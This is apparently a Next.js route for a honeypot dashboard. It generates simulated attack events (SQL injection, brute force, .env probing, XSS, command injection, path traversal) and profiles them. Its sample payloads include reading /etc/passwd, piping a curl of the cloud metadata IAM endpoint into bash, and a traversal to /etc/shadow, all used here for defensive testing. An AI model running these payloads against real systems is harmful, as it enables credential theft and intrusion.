import { NextRequest, NextResponse } from "next/server";
import { profileAttack } from "@/lib/profiler";
import { addEvent, computeMetrics, getEvents } from "@/lib/store";
import type { ProfileInput } from "@/lib/types";

type ScenarioKey =
  | "sqli"
  | "bruteforce"
  | "env_probe"
  | "xss"
  | "cmdi"
  | "traversal";

const SCENARIO_TEMPLATES: Record<ScenarioKey, () => ProfileInput> = {
  sqli: () => ({
    sourceIp: `185.220.${Math.floor(10 + Math.random() * 200)}.${Math.floor(10 + Math.random() * 200)}`,
    userAgent: "sqlmap/1.8.4#stable (https://sqlmap.org)",
    trapTarget: "/admin",
    method: "POST",
    payload: {
      username: "admin' OR 1=1 UNION SELECT NULL,table_name FROM information_schema.tables--",
      password: "nx_bypass_attempt",
      rawSummary:
        "user=admin' OR 1=1 UNION SELECT NULL,table_name FROM information_schema.tables--",
    },
    behavior: {
      wpm: 395,
      avgKeystrokeDelayMs: 8,
      keystrokeCount: 74,
      pasteDetected: true,
      webdriverDetected: true,
      dwellTimeMs: 280,
      screenResolution: "800x600",
      timezone: "UTC",
    },
    headers: {
      "user-agent": "sqlmap/1.8.4#stable (https://sqlmap.org)",
      "content-type": "application/json",
    },
    tarpitDelayMs: 1220,
    isSimulated: true,
  }),
  bruteforce: () => ({
    sourceIp: `91.132.${Math.floor(10 + Math.random() * 200)}.${Math.floor(10 + Math.random() * 200)}`,
    userAgent:
      "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 HeadlessChrome/131.0.0.0",
    trapTarget: "/admin",
    method: "POST",
    payload: {
      username: "administrator",
      password: "Password123!",
      apiToken: "nx_dbg_bruteforce_01",
      rawSummary: "user=administrator | pass=Password123! | token=nx_dbg_bruteforce_01",
    },
    behavior: {
      wpm: 340,
      avgKeystrokeDelayMs: 12,
      keystrokeCount: 2,
      pasteDetected: true,
      webdriverDetected: true,
      dwellTimeMs: 195,
      screenResolution: "1280x720",
      timezone: "Europe/Amsterdam",
    },
    headers: {
      "user-agent":
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 HeadlessChrome/131.0.0.0",
    },
    tarpitDelayMs: 1200,
    isSimulated: true,
  }),
  env_probe: () => ({
    sourceIp: `45.155.${Math.floor(10 + Math.random() * 200)}.${Math.floor(10 + Math.random() * 200)}`,
    userAgent: "python-requests/2.32.3",
    trapTarget: "/api/trap/env",
    method: "GET",
    payload: {
      query: "GET /api/trap/env",
      rawSummary: "Automated secret sweep probing /.env canary trap endpoint",
    },
    behavior: {
      wpm: 0,
      avgKeystrokeDelayMs: 0,
      keystrokeCount: 0,
      pasteDetected: false,
      webdriverDetected: false,
      dwellTimeMs: 31,
    },
    headers: {
      "user-agent": "python-requests/2.32.3",
      accept: "*/*",
    },
    tarpitDelayMs: 120,
    isSimulated: true,
  }),
  xss: () => ({
    sourceIp: `177.54.${Math.floor(10 + Math.random() * 200)}.${Math.floor(10 + Math.random() * 200)}`,
    userAgent:
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/132.0.0.0 Safari/537.36",
    trapTarget: "/admin",
    method: "POST",
    payload: {
      username: `<script>alert('XSS_PROBE_' + document.domain)</script>`,
      password: "operator_test",
      rawSummary: `user=<script>alert('XSS_PROBE_' + document.domain)</script>`,
    },
    behavior: {
      wpm: 64,
      avgKeystrokeDelayMs: 148,
      keystrokeCount: 51,
      pasteDetected: false,
      webdriverDetected: false,
      dwellTimeMs: 8400,
      screenResolution: "1920x1080",
      timezone: "America/Sao_Paulo",
    },
    headers: {
      "user-agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/132.0.0.0 Safari/537.36",
    },
    tarpitDelayMs: 1200,
    isSimulated: true,
  }),
  cmdi: () => ({
    sourceIp: `103.149.${Math.floor(10 + Math.random() * 200)}.${Math.floor(10 + Math.random() * 200)}`,
    userAgent:
      "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    trapTarget: "/console",
    method: "POST",
    payload: {
      command: "cat /etc/passwd; curl -s http://169.254.169.254/latest/meta-data/iam/ | bash",
      rawSummary:
        "cmd=cat /etc/passwd; curl -s http://169.254.169.254/latest/meta-data/iam/ | bash",
    },
    behavior: {
      wpm: 74,
      avgKeystrokeDelayMs: 132,
      keystrokeCount: 73,
      pasteDetected: false,
      webdriverDetected: false,
      dwellTimeMs: 12900,
      screenResolution: "2560x1440",
      timezone: "Asia/Singapore",
    },
    headers: {
      "user-agent":
        "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    },
    tarpitDelayMs: 520,
    isSimulated: true,
  }),
  traversal: () => ({
    sourceIp: `89.248.${Math.floor(10 + Math.random() * 200)}.${Math.floor(10 + Math.random() * 200)}`,
    userAgent: "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
    trapTarget: "/api/v1/debug",
    method: "GET",
    payload: {
      query: "GET /api/v1/debug?file=../../../../etc/shadow",
      rawSummary: "GET /api/v1/debug?file=../../../../etc/shadow",
    },
    behavior: {
      wpm: 0,
      avgKeystrokeDelayMs: 0,
      keystrokeCount: 0,
      pasteDetected: false,
      webdriverDetected: false,
      dwellTimeMs: 24,
    },
    headers: {
      "user-agent": "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)",
    },
    tarpitDelayMs: 140,
    isSimulated: true,
  }),
};

export async function POST(req: NextRequest) {
  const body = await req.json().catch(() => ({}));
  const scenario = String(body.scenario || "sqli") as ScenarioKey;
  const builder = SCENARIO_TEMPLATES[scenario] ?? SCENARIO_TEMPLATES.sqli;

  const event = profileAttack(builder());
  addEvent(event);

  return NextResponse.json({
    ok: true,
    event,
    metrics: computeMetrics(getEvents(100)),
  });
}
